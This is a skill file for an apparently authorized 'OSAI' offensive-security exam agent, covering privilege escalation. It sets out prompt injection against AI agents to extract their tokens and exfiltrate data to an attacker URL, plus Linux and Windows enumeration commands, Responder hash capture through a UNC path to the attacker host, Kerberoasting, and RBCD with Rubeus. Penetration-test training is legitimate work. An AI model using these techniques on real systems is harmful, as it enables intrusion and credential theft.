---
name: phase-priv-esc
description: >-
  Phase 3 skill for the OSAI exam: privilege escalation after foothold, in
  three tracks - AI-layer (over-privileged agent/MCP tools, agent-held tokens,
  injection-to-action), traditional host (Linux/Windows checklists), and
  domain/AD. Includes stealth rules and the mandatory flag checkpoint after
  every privilege change. Technique depth: DIRECT_SCRAPE/SKILLS/03-09, 11.
---

# Phase 3 - Privilege Escalation

Authorized OSAI exam use only. Work only against assigned targets.

Run this phase after any foothold (shell, agent tool access, or authenticated
session) on a host. Resident references: skill 00 (tokens, scoring), skill 12
(evidence protocol, flag checkpoint), `collection/tools-locations.md` (fixed
tool paths), `collection/pivoting.md` (once you need to move sideways).

Three tracks - work them in order of expected value: AI-layer first on
AI-hosts (often the intended path and the point-value path), traditional host
second, domain/AD when a foothold joins a domain.

## Track A - AI-layer privilege escalation (AI hosts)

The agent's own access IS the privilege boundary. Escalate by making the agent
exercise access you do not have:

1. **Enumerate the agent's tools and their scopes** (skill 03 section 1):
   `/openapi.json`, tool lists, `/health` capability fields. Note which tools
   touch files, databases, cloud APIs, or other users' data.
2. **Over-privileged tool abuse** (skills 03, 07): a `file_read`/`file_search`
   or diagnostic tool that reaches beyond its documented scope reads config
   files, `.env`, cloud credentials, other tenants' data. Test boundaries with
   benign probes first (canary file, own-directory read), then expand.
3. **Agent-held credentials** (skill 03 section 2): extract connection strings
   and tokens the agent holds (DB, Slack `xoxb-`, cloud `AKIA`, API keys) via
   output-reformatting evasion, then validate them against the real service
   with the matching client (psql/mysql/impacket/ssh/ldap or the owning API).
   Validated credentials often unlock direct host access - that is the escalation.
4. **Injection-to-action** (skills 03, 04, 05): indirect prompt injection that
   makes the agent perform a privileged action (write to a store, call an admin
   tool, send data to an attacker URL). Always demonstrate benign baseline
   before the modified request (report-agent/report-skills.md section 3).
5. **Cross-session / cross-user data access** (skill 03 section 4.2): predictable
   `session_id` schemes let you read other users' sessions - other users'
   secrets are a privilege boundary crossing.
6. **RAG / vector-store data access** (skills 05, 06): retrieval manipulation
   and direct vector-DB queries expose restricted corpora without any host shell.

AI-layer objectives frequently do NOT require a shell - sensitive data
extraction, state modification, or unauthorized action execution counts as the
objective (skill 00 section 3). Capture proof accordingly.

## Track B - Traditional host privilege escalation

### Linux

```bash
id; whoami; hostname; ip a
sudo -l                                   # sudo rights (nopasswd entries first)
find / -perm -4000 -type f 2>/dev/null    # SUID binaries
getcap -r / 2>/dev/null                   # file capabilities
cat /etc/crontab; ls -la /etc/cron.*      # cron jobs (writable scripts?)
find / -writable -type f 2>/dev/null | grep -v proc   # writable paths in service context
uname -a; cat /etc/os-release             # version -> known-CVE check
cat ~/.bash_history /home/*/.bash_history 2>/dev/null
```

Escalation patterns: sudo misconfigurations, SUID/capability abuse, writable
cron/service scripts, kernel or service version CVEs, credentials in history/
config files, SSH keys in `~/.ssh`. Clean up any artifact you drop.

### Windows

```cmd
whoami /priv
whoami /all
net users
net localgroup administrators
```

Checklist: `SeImpersonatePrivilege`/`SeDebugPrivilege` (token-manipulation
paths), unquoted service paths (`wmic service get name,pathname,startmode`),
writable service binaries, `AlwaysInstallElevated` registry keys, scheduled
tasks running as SYSTEM with writable scripts, installed-software known CVEs
(version enumeration first), credentials in config files / PSReadLine history /
`appsettings.json`, cached domain credentials. Check Defender/EDR state before
choosing tooling:

```cmd
powershell -c "Get-MpComputerStatus | select AntivirusEnabled,RealTimeProtectionEnabled"
```

Stealth: prefer living-off-the-land (built-in admin tools, WMI, PowerShell)
over dropped binaries; every dropped artifact is a detection opportunity and a
cleanup item. Document each system modification and its cleanup plan (RoE:
minimize disruption).

### Service-specific & credential-capture notes (MSSQL, Responder, Rubeus)

- **MSSQL**: if an MSSQL server is reachable, enumerate it with `mssqlpwner`
  and follow the attack paths it surfaces - typically abuse of **linked SQL
  servers**, NetNTLM capture (below), or pass-the-hash via `mssqlpwner`
  itself. Expect `xp_cmdshell`-style command execution once you hold
  `sysadmin`.
- **NetNTLMv2 capture with Responder** (runs on Kali): start
  `responder -I <IFACE>` (interface facing the targets) and capture hashes
  when (a) MSSQL is made to authenticate to your Responder over SMB, or
  (b) a web app has **LFI -> upgrade to RFI**: point the include parameter
  at `\\<KALI_OSAI_IP>\share\file` (SMB UNC syntax) so the target host
  authenticates to Kali and you capture its NTLMv2 hash. Crack offline
  (hashcat mode 5600), then feed results into `credentials.md` and spray
  with credspray (`collection/pivoting.md` section 3).
- **Rubeus for delegation attacks**: if Resource-Based Constrained Delegation
  (RBCD) attempted directly from Kali does not work, run **Rubeus** (staged on
  Kali, executed on the Windows foothold - e.g. via Sliver `execute-assembly`)
  to perform the delegation attack from the foothold instead.
- **PowerView** or **Powermad** might be needed for Rubeus-based usage. These can be obtained from kali by running powersploit and navigating to the recon folder, where they can then be served by a http server, transferred to the victim, and imported using `. .\PowerView.ps1`

## Track C - Domain / AD escalation

Once any domain-joined foothold exists:

1. AD recon: collect with BloodHound/SharpHound (path in
   `collection/tools-locations.md` - run the collector on a foothold, transfer
   the zip to Kali, import in the BloodHound GUI; log the collection in the
   activity log), or query LDAP directly (`[adsisearcher]`, `ldapsearch`) -
   map users, groups, SPNs, delegations, GPOs, trusts. Update the ledger with
   every new principal.
2. **Credential attacks**: Kerberoasting (SPN accounts), AS-REP roasting
   (no-preauth users), credential reuse from `credentials.md` across hosts
   (validate/spray with credspray - `collection/pivoting.md` section 3;
   per-host testing, watch lockout risk: one attempt per cred per host unless
   the ledger says otherwise).
3. **Privilege paths**: delegation abuse (RBCD via Rubeus from the foothold
   if direct-from-Kali fails - see Track B service notes), GPO write abuse,
   group membership changes (document + plan reversal), AD CS if present.
4. **DC objective**: the Domain Controller flag is a scored objective -
   treat reaching the DC as a phase goal, not an afterthought (skill 00
   section 3 scoring).

Technique depth: skill 11 (capstone AD patterns), skill 09 (cloud/Entra legs).

## Stealth rules (all tracks)

- One change at a time; verify effect before stacking another.
- Loud techniques (mass exploitation, noisy scanners, known-malware binaries)
  only when quiet paths are exhausted - and expect the SOC to see them.
- Disable/re-enable security tooling only with a documented restore step and
  operator awareness; never leave a host more exposed than you found it.
  Scripts like `dropAV.ps1` (for-osep) disable Defender entirely - on exam
  targets that is a destructive action: do NOT run them without operator
  approval plus a documented restore plan (AGENTS.md hard rules).
- Every credential you gain goes into `credentials.md` immediately (skill 12
  section 2.5) - it drives every later phase.

## Mandatory flag checkpoint (after EVERY privilege change or objective)

Per skill 12 section 6 - do not skip, the report agent depends on it:

1. Confirm `whoami`/`id`, hostname, IP, and privilege level.
2. Preserve the exact retrieval command and complete value in the activity log
   and skeleton working-report.
3. Append the flag to `flags.txt` (engagement root, append-only, Kali `date`
   timestamp - never target-host time) in the exact 5-field format.
4. Capture one clear screenshot (target address visible) - you verify this
   one yourself via `read_file`.
5. Update the target ledger and confirmed score; record cleanup state.
6. Verify the evidence package has command, output, identity, screenshot, and
   the `flags.txt` entry before continuing (skill 12 section 6 step 7).

## Exit criteria

- [ ] Highest practical privilege on the current host obtained or ruled out
      (with the negative result logged).
- [ ] All new credentials in `credentials.md`; all flags in `flags.txt`.
- [ ] Cleanup state recorded for every modification.
- [ ] Next action chosen: pivot deeper (`collection/pivoting.md`) or move to
      the next target/objective.
